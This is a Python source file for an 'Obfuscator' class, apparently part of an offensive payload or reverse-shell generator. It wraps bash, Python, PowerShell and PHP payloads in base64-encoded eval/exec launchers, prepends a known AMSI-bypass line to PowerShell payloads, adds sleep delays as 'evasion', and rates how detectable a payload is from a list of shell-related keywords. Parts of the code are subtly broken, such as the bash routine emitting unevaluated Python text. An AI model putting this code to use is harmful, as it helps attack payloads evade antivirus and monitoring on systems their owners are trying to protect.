import random
import string
import base64
import re

class Obfuscator:
    def __init__(self):
        self.var_chars = string.ascii_letters
    
    def obfuscate(self, payload, shell_type):
        if shell_type == 'bash':
            return self._obfuscate_bash(payload)
        elif shell_type == 'python':
            return self._obfuscate_python(payload)
        elif shell_type == 'powershell':
            return self._obfuscate_powershell(payload)
        elif shell_type == 'php':
            return self._obfuscate_php(payload)
        else:
            return self._generic_obfuscation(payload)
    
    def add_evasion(self, payload, shell_type):
        if shell_type == 'powershell':
            return self._powershell_amsi_bypass(payload)
        elif shell_type == 'python':
            return self._python_evasion(payload)
        elif shell_type == 'bash':
            return self._bash_evasion(payload)
        return payload
    
    def calculate_detection_score(self, payload):
        score = 100
        
        suspicious_keywords = ['exec', 'eval', 'socket', 'tcp', 'shell', 'bash', 'cmd', 'powershell']
        for keyword in suspicious_keywords:
            if keyword.lower() in payload.lower():
                score -= 5
        
        if len(payload) > 500:
            score -= 10
        
        if 'base64' in payload.lower():
            score += 15
        
        return max(0, min(100, score))
    
    def _obfuscate_bash(self, payload):
        var1 = self._random_var()
        var2 = self._random_var()
        
        parts = payload.split('/')
        obfuscated = f"{var1}=${{PATH%%:*}}; {var2}={{''.join(parts[0:2])}}/{'/'.join(parts[2:])}; eval $({var2})"
        
        return obfuscated
    
    def _obfuscate_python(self, payload):
        encoded = base64.b64encode(payload.encode()).decode()
        
        var = self._random_var()
        obfuscated = f"import base64;{var}='{encoded}';exec(base64.b64decode({var}))"
        
        return obfuscated
    
    def _obfuscate_powershell(self, payload):
        encoded = base64.b64encode(payload.encode('utf-16le')).decode()
        
        obfuscated = f"powershell -EncodedCommand {encoded}"
        
        return obfuscated
    
    def _obfuscate_php(self, payload):
        encoded = base64.b64encode(payload.encode()).decode()
        
        obfuscated = f"php -r 'eval(base64_decode(\"{encoded}\"));'"
        
        return obfuscated
    
    def _generic_obfuscation(self, payload):
        return payload.replace(' ', '${IFS}')
    
    def _powershell_amsi_bypass(self, payload):
        amsi_bypass = """[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true);"""
        
        return amsi_bypass + payload
    
    def _python_evasion(self, payload):
        evasion = """import time; time.sleep(2); """
        
        return evasion + payload
    
    def _bash_evasion(self, payload):
        evasion = f"sleep $(({random.randint(1,3)})); "
        
        return evasion + payload
    
    def _random_var(self, length=8):
        return ''.join(random.choices(self.var_chars, k=length))
